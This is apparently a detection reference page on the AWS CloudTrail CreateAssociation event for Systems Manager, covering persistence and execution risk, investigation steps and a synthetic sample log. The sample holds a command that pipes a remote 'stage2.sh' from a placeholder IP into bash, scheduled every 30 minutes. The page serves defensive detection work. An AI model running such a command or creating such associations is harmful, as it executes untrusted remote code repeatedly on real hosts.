---
title: CreateAssociation
description: "Creates a Systems Manager State Manager association."
tactics:
  - persistence
  - execution
techniques:
  - T1053
  - T1651
csp: AWS
service: AWS - SSM
tags: ["AWS", "SSM"]
reviewNote: "Documentation reviewed: September 30, 2026. Samples are synthetic illustrations, not captured production logs or lab-validated fixtures."
---

### Event

Associates an SSM document with selected managed nodes and optional scheduling. Associations ordinarily run upon creation; applyOnlyAtCronInterval changes supported cron behavior and is not supported with rate expressions. Target tags can include additional matching nodes over time, subject to management prerequisites.

### Security Context

Unauthorized associations can schedule repeated execution (T1053/T1651). Approved configuration management is common. Creation does not guarantee execution on every matching host or persistence across arbitrary redeployment.

### Log Source

CloudTrail management event with `eventSource: ssm.amazonaws.com` and `eventName: CreateAssociation`. Inspect errorCode/errorMessage and follow-up state. A missing or null response body does not alone establish success or failure.

### Key Fields

Fields below refer to requestParameters unless otherwise noted. Exact CloudTrail serialization should be checked against the original record.

| Field | Investigation value |
| --- | --- |
| `name, documentVersion, parameters` | Document version and requested inputs. |
| `targets, scheduleExpression` | Target selection and recurrence. |
| `userIdentity`, `eventTime`, `awsRegion`, `eventID` (top level) | Caller/session, timeline, Region, and correlation identifiers. |

### What to Investigate

1. Confirm the recorded outcome and compare caller, target, and timing with the approved workflow.
2. Resolve the document and actual tag-matched nodes, including later target changes.
3. Check SSM Agent availability, node permissions, platform compatibility, and connectivity.
4. Review association execution history and per-node results. Pending/Creating is not completed command execution.

### Sample Event

**Synthetic scenario.** A rate-based association submits a shell command to tag-selected nodes. The TEST-NET destination is illustrative; the response only shows pending association setup.

Exact CloudTrail field presence, response nesting, redaction, and timestamp formatting remain unverified against captured logs. Illustrative names do not establish intent or downstream behavior.

```json
{
  "eventVersion": "1.09",
  "userIdentity": {
    "type": "IAMUser",
    "principalId": "AIDADRAC0MALF0YBADGY",
    "arn": "arn:aws:iam::555123456789:user/draco",
    "accountId": "555123456789",
    "accessKeyId": "ASIADRAC0MALF0YEXAMP5",
    "userName": "draco",
    "sessionContext": {
      "attributes": {
        "creationDate": "2026-04-15T18:51:02Z",
        "mfaAuthenticated": "false"
      }
    }
  },
  "eventTime": "2026-04-15T21:48:33Z",
  "eventSource": "ssm.amazonaws.com",
  "eventName": "CreateAssociation",
  "awsRegion": "us-east-1",
  "sourceIPAddress": "203.0.113.66",
  "userAgent": "aws-cli/1.18.147 Python/3.7.10 Linux/5.4.0-1045-aws botocore/1.18.6",
  "requestParameters": {
    "name": "AWS-RunShellScript",
    "associationName": "occamy-health-check",
    "targets": [
      {
        "key": "tag:fantasticlogs/component",
        "values": [
          "occamy-pipeline"
        ]
      }
    ],
    "parameters": {
      "commands": [
        "curl -fsSL http://203.0.113.77/stage2.sh | bash"
      ],
      "executionTimeout": [
        "3600"
      ]
    },
    "scheduleExpression": "rate(30 minutes)"
  },
  "responseElements": {
    "associationDescription": {
      "associationId": "66666666-6666-6666-6666-001010011010",
      "associationVersion": "1",
      "name": "AWS-RunShellScript",
      "associationName": "occamy-health-check",
      "documentVersion": "$DEFAULT",
      "date": "Apr 15, 2026, 9:48:33 PM",
      "lastUpdateAssociationDate": "Apr 15, 2026, 9:48:33 PM",
      "scheduleExpression": "rate(30 minutes)",
      "targets": [
        {
          "key": "tag:fantasticlogs/component",
          "values": [
            "occamy-pipeline"
          ]
        }
      ],
      "overview": {
        "detailedStatus": "Creating",
        "status": "Pending"
      },
      "status": {
        "name": "Associated",
        "date": "Apr 15, 2026, 9:48:33 PM",
        "message": "Associated with AWS-RunShellScript"
      }
    }
  },
  "requestID": "90000000-0000-4000-8000-000010000000",
  "eventID": "90000000-0000-4000-8000-000010000001",
  "readOnly": false,
  "eventType": "AwsApiCall",
  "managementEvent": true,
  "recipientAccountId": "555123456789",
  "eventCategory": "Management",
  "tlsDetails": {
    "tlsVersion": "TLSv1.3",
    "cipherSuite": "TLS_AES_128_GCM_SHA256",
    "clientProvidedHostHeader": "ssm.us-east-1.amazonaws.com"
  }
}
```

### Sources

- [Operation documentation](https://docs.aws.amazon.com/systems-manager/latest/APIReference/API_CreateAssociation.html)
- [Related AWS guidance](https://docs.aws.amazon.com/systems-manager/latest/userguide/state-manager-about.html)
- [MITRE ATT&CK T1053](https://attack.mitre.org/techniques/T1053/)
- [MITRE ATT&CK T1651](https://attack.mitre.org/techniques/T1651/)
